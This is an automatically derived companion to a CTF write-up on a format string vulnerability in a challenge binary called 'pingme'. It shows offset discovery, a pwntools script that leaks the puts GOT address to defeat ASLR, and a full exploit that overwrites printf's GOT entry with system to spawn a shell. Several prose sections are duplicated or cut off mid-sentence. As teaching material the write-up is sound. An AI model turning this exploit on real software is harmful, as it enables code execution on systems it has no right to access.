# Format String: Overwrite GOT Address

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D226F112FCBA35BE`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/Format String/overwrite-got-system.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Format%20String/overwrite-got-system.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Now, since we know how the program works we need to trigger the vulnerability and find the offset of the input on the stack. Let's run the program:- Since we give %x and we can see that there are some hex values, then we try AAAA and a couple of %x and then we see the output AAAA-40-ff925b78-8048638-0-0-13-41414141, we can see that the given AAAA in hex value 41414141 at the offset 7, which will be used in further exploit.

## Concept

Now, since we know how the program works we need to trigger the vulnerability and find the offset of the input on the stack. Let's run the program:- Since we give %x and we can see that there are some hex values, then we try AAAA and a couple of %x and then we see the output AAAA-40-ff925b78-8048638-0-0-13-41414141, we can see that the given AAAA in hex value 41414141 at the offset 7, which will be used in further exploit.

## Objective

Reproduce the documented solution for Format String: Overwrite GOT Address and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Triggering the Vulnerability and Finding Offsets
- Defeating ASLR: Leaking GOT address
- Defeating ASLR: Leaking GOT address (command 2)
- Pwning Time

## Tools

python, pwntools, gdb, checksec, file

## Phases

### analysis: Triggering the Vulnerability and Finding Offsets

Now, since we know how the program works we need to trigger the vulnerability and find the offset of the input on the stack. Let's run the program:- Since we give %x and we can see that there are some hex values, then we try AAAA and a couple of %x and then we see the output AAAA-40-ff925b78-8048638-0-0-13-41414141, we can see that the given AAAA in hex value 41414141 at the offset 7, which will be used in further exploit.

Documented artifact:
d4mianwayne@oracle:~/Pwning/fmt$ ./pingme 
Ping me
%x-%x-%x-%x
40-ff925b78-8048638-0
%x-%x-%x
40-ff925b78-8048638
AAAA-%x-%x-%x-%x-%x-%x-%x
AAAA-40-ff925b78-8048638-0-0-13-41414141
^C

**Expected:** we see the output AAAA-40-ff925b78-8048638-0-0-13-41414141, we can see that the given AAAA in hex value 41414141 at the offset 7, which will be used in further exploit.

### analysis: Defeating ASLR: Leaking GOT address

Since we know that ASLR is enabled we have to leak a GOT address to calculate the address of LIBC base address, to leak an address we have to give %8$s and GOT address. Then the payload will look like this:- Now, let's make a pwntools' exploit:- Running the exploit and continuing:- Now, continuing the process:- Let's check the puts address in gdb with p puts and see if it equals to what we recieved:- Great, we have leaked a libc address, now we need to calculate the lhe base address, we know the

Documented artifact:
------------------------------
|   "%8$s" |   GOT address   |
------------------------------

### analysis: Defeating ASLR: Leaking GOT address (command 2)

Since we know that ASLR is enabled we have to leak a GOT address to calculate the address of LIBC base address, to leak an address we have to give %8$s and GOT address. Then the payload will look like this:- Now, let's make a pwntools' exploit:- Running the exploit and continuing:- Now, continuing the process:- Let's check the puts address in gdb with p puts and see if it equals to what we recieved:- Great, we have leaked a libc address, now we need to calculate the lhe base address, we know the

```python
#!/usr/bin/python3
from pwn import *

p = process("./pingme") # Starting local process

libc = ELF("/lib/i386-linux-gnu/libc.so.6")

puts_got = 0x8049980 # GOT address of `puts`

payload = b"%8$s"      # To print the address
payload += p32(puts_got) # The address to be printed

pause()  # Pausing the execution to attach it in `gdb`
p.sendlineafter(b"me\n", payload) # Send the payload after the delimiter
puts_leak = u32(p.recv(4).strip().ljust(4, b"\x00")) # Recieve the 4 bytes, align it and then parse it accordingly.
log.info("puts@libc: "+hex(puts_leak)) # Print the hex value of the leaked `puts`
p.interactive() # Interactive mode
```

### analysis: Pwning Time

Now, we gotta overwrite the GOT of printf with system so that if we give any input to printf the input will be redirected to system. For example, like if we gave cat flag.txt to the input the printf will print cat flag.txt but since now, it's GOT points to system, giving cat flag.txt will take it as a system command and read the flag.txt file. We will be using fmtstr_payload function of pwntools to generate the payload which will be used to overwrite the GOT address of printf with system:- Attac

```r
from pwn import *

p = process("./pingme") # Start the process
 
libc = ELF("/lib/i386-linux-gnu/libc.so.6") # pwntools' `ELF`

puts_got = 0x8049980      # `puts` GOT to leak
printf = 0x8049974        # `printf` GOT to overwrite
payload = b"%8$s"         # Leaking the GOT address
payload += p32(puts_got)  # The address to be leaked

p.sendlineafter(b"me\n", payload)                    # Send payload after the `me\n`
puts_leak = u32(p.recv(4).strip().ljust(4, b"\x00")) # Recieving 4 bytes and  unpacking it
log.info("puts@libc: "+hex(puts_leak))               # Printing the leak address as hex
 
libc.address = puts_leak - libc.symbols['puts']      # Updating the libc base by subtracting 
system = libc.symbols['system']                      # `system` address 
payload = fmtstr_payload(7, {printf:  system})       # Overwiting the GOT address of `printf` with `system` address
p.sendline(payload)                                  # Sending payload 
p.sendline(b"/bin/bash\x00")                         # Sending `/bin/bash` to spawn shell
p.interactive()                                      # Interactive mode
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/Format String/overwrite-got-system.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Format%20String/overwrite-got-system.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
